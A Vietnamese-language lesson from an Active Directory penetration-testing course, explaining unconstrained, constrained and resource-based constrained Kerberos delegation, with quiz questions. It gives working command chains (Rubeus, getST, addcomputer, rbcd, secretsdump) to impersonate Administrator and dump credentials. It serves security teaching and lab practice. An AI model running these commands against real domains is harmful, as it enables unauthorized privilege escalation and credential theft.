# 5. Kerberos delegation

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu ba kiểu Kerberos delegation (unconstrained, constrained, RBCD), vì sao mỗi kiểu bị lạm dụng, và cách khai thác RBCD — kiểu hay gặp nhất khi kết chuỗi với các quyền ghi.

</div>

## Hiểu: delegation là gì và vì sao tồn tại

Hãy tưởng tượng bạn đăng nhập một web app, và web app cần truy cập cơ sở dữ liệu *với tư cách bạn*. Web app phải "hành động thay mặt" bạn tới DB. **Kerberos delegation** là cơ chế cho phép một dịch vụ dùng danh tính của người dùng để truy cập dịch vụ khác.

Tính năng hữu ích này, khi cấu hình sai, thành đường chiếm quyền: nếu bạn kiểm soát một tài khoản *được phép delegation*, bạn có thể ép nó hành động thay mặt một người dùng quyền cao (kể cả Administrator).

Có ba kiểu, từ nguy hiểm/rộng tới hẹp:

## Unconstrained delegation (ủy quyền không giới hạn)

**Cơ chế:** máy có cờ này được nhận và *lưu lại TGT* của bất kỳ người dùng nào xác thực tới nó. Có TGT của ai = mạo danh người đó đi bất cứ đâu.

**Lạm dụng:** nếu bạn chiếm một máy có unconstrained delegation, bạn chờ (hoặc ép) một tài khoản quyền cao xác thực tới nó, rồi trích TGT của họ.

```powershell
# Tìm máy có unconstrained delegation
Get-DomainComputer -Unconstrained
# Theo dõi và trích TGT đến (Windows)
Rubeus.exe monitor /interval:5
```

Kết hợp với **coercion** ([bài trước](/ad-nangcao/relay-coerce)): ép DC xác thực tới máy unconstrained của bạn → tóm TGT của DC → chiếm domain. Đây là "unconstrained delegation + PrinterBug" kinh điển.

## Constrained delegation (ủy quyền có giới hạn)

**Cơ chế:** tài khoản được phép delegation *chỉ tới một danh sách dịch vụ cụ thể* (thuộc tính `msDS-AllowedToDelegateTo`). An toàn hơn unconstrained — nhưng vẫn lạm dụng được nhờ phần mở rộng **S4U2Self/S4U2Proxy**.

**Lạm dụng:** nếu bạn kiểm soát tài khoản có constrained delegation tới dịch vụ X, bạn dùng S4U để tự xin một service ticket *tới X với tư cách bất kỳ ai* — kể cả Administrator.

```bash
# getST (impacket): mạo danh administrator tới dịch vụ đích
getST.py -spn 'cifs/target.corp.local' -impersonate administrator \
    'corp.local/svc_account:Password123'
```

Một điểm tinh tế: do lạm dụng SPN chỉ là *tên*, thường có thể đổi phần dịch vụ (vd từ `cifs` sang dịch vụ khác trên cùng host) để mở rộng quyền truy cập.

## RBCD — Resource-Based Constrained Delegation

**Cơ chế:** giống constrained delegation nhưng quyền được đặt ở **phía tài nguyên đích**, qua thuộc tính `msDS-AllowedToActOnBehalfOfOtherIdentity` của *máy đích*. Nói cách khác, máy đích tự khai "tôi cho phép tài khoản Y hành động thay người dùng khi truy cập tôi".

**Vì sao RBCD quan trọng với kẻ tấn công:** vì quyền nằm ở một *thuộc tính ghi được*, nếu bạn có quyền **GenericWrite/GenericAll/WriteProperty** trên một máy (thường tìm thấy qua [lạm dụng ACL](/active-directory/acl)), bạn tự *ghi* quyền RBCD cho một tài khoản bạn kiểm soát, rồi dùng S4U để chiếm máy đó. RBCD là cách phổ biến nhất để biến "quyền ghi trên một máy" thành "shell SYSTEM trên máy đó".

### Khai thác RBCD (từ Linux)

Điều kiện: bạn có quyền ghi thuộc tính trên máy đích (`TARGET$`), và tạo được một tài khoản máy (MachineAccountQuota mặc định = 10 cho phép user thường tạo máy).

```bash
# 1. Tạo một tài khoản máy bạn kiểm soát (dùng làm "tài khoản được ủy quyền")
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Evil123!' \
    'corp.local/user:Password123'

# 2. Ghi quyền RBCD trên máy đích: cho EVIL$ được hành động thay người khác tới TARGET$
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write \
    'corp.local/user:Password123'
# (hoặc: bloodyAD ... add rbcd TARGET EVIL)

# 3. Dùng S4U để xin ST tới TARGET với tư cách administrator
getST.py -spn 'cifs/target.corp.local' -impersonate administrator \
    'corp.local/EVIL$:Evil123!'

# 4. Dùng vé để truy cập TARGET với tư cách administrator
export KRB5CCNAME=administrator@cifs_target.corp.local@CORP.LOCAL.ccache
secretsdump.py -k -no-pass target.corp.local
```

## So sánh nhanh

| Kiểu | Quyền đặt ở đâu | Điều kiện lạm dụng điển hình |
| --- | --- | --- |
| Unconstrained | trên máy delegation | chiếm máy đó + coerce nạn nhân quyền cao |
| Constrained | trên tài khoản nguồn (`msDS-AllowedToDelegateTo`) | kiểm soát tài khoản nguồn đó |
| RBCD | trên máy đích (`msDS-AllowedToActOnBehalf...`) | có quyền **ghi** thuộc tính của máy đích |

## Chứng minh (Windows thật)

RBCD là bài tập tuyệt vời để nối với [lạm dụng ACL](/active-directory/acl): tìm một máy bạn có GenericWrite (qua BloodHound), rồi chạy chuỗi addcomputer → rbcd → getST. Thực hành trên GOAD hoặc máy HTB có delegation.

**Câu hỏi vì sao:** Vì sao RBCD lại là "điểm đến" tự nhiên của nhiều cạnh ACL như GenericWrite trên một máy tính?

::: details Đáp án
Quyền RBCD được lưu trong một *thuộc tính* (`msDS-AllowedToActOnBehalfOfOtherIdentity`) của đối tượng máy. Bất kỳ quyền nào cho phép *ghi thuộc tính* của máy đó (GenericWrite, GenericAll, WriteProperty) đều cho phép bạn tự đặt quyền RBCD. Kết hợp MachineAccountQuota mặc định (tạo được tài khoản máy) và S4U, bạn biến "ghi được một thuộc tính" thành "mạo danh Administrator trên máy đó". Vì GenericWrite trên máy tính rất hay gặp trong các path của BloodHound, RBCD trở thành bước khai thác tiêu chuẩn.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Ba kiểu delegation khác nhau ở nơi đặt quyền thế nào?</p>
<ul class="mcq-opts">
<li data-correct="true">Unconstrained: trên máy delegation; Constrained: trên tài khoản nguồn; RBCD: trên máy đích</li>
<li>Cả ba đặt trên DC</li>
<li>Cả ba đặt trên tài khoản nguồn</li>
<li>Không kiểu nào lưu quyền ở đâu cả</li>
</ul>
<div class="mcq-exp">

RBCD đặt quyền ở thuộc tính của máy đích (`msDS-AllowedToActOnBehalf...`) — nên quyền ghi trên máy đó là đủ.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao unconstrained delegation + coercion nguy hiểm tới mức chiếm domain?</p>
<ul class="mcq-opts">
<li>Vì nó crack mật khẩu</li>
<li data-correct="true">Máy unconstrained lưu lại TGT của ai xác thực tới nó; ép DC xác thực → tóm TGT của DC</li>
<li>Vì nó tắt Kerberos</li>
<li>Vì nó là Domain Admin</li>
</ul>
<div class="mcq-exp">

Có TGT của DC = mạo danh DC đi bất cứ đâu → chiếm domain.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao RBCD là "điểm đến" tự nhiên của cạnh GenericWrite trên một máy?</p>
<ul class="mcq-opts">
<li>Vì GenericWrite cho quyền Domain Admin</li>
<li>Vì RBCD không cần quyền gì</li>
<li data-correct="true">Vì quyền RBCD nằm trong một thuộc tính ghi được; GenericWrite cho phép tự đặt nó, rồi dùng S4U chiếm máy</li>
<li>Vì GenericWrite xóa được EDR</li>
</ul>
<div class="mcq-exp">

Kết hợp MachineAccountQuota mặc định (tạo tài khoản máy) + S4U, "ghi một thuộc tính" thành "mạo danh Administrator trên máy đó".

</div>
</div>

→ Tiếp theo: [6. Trust giữa domain](/ad-nangcao/trust)
